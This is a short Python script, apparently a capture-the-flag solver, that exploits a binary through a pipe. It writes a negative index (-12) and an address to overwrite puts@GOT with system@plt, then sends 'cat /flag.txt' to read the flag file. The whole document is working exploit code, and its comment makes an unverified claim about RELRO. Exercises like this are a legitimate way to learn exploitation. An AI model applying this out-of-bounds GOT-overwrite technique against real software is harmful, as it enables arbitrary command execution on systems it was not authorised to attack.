import sys, time
# stdin/stdout pipe solver: puts@GOT (0x404000, writable despite full RELRO page rounding) -> system@plt
def w(b): sys.stdout.buffer.write(b); sys.stdout.buffer.flush()
r = sys.stdin.buffer
time.sleep(1)
w(b"-12\n"); time.sleep(0.5)
w(b"%d\n" % 0x4010a4); time.sleep(1)
w(b"cat /flag.txt\n"); w(b"cat /flag.txt\n")
import select
end = time.time()+5; data=b""
while time.time()<end:
    if select.select([r],[],[],0.5)[0]:
        c = r.read1(4096) if hasattr(r,'read1') else r.read(1)
        if not c: break
        data += c
sys.stderr.write(data.decode(errors='replace'))
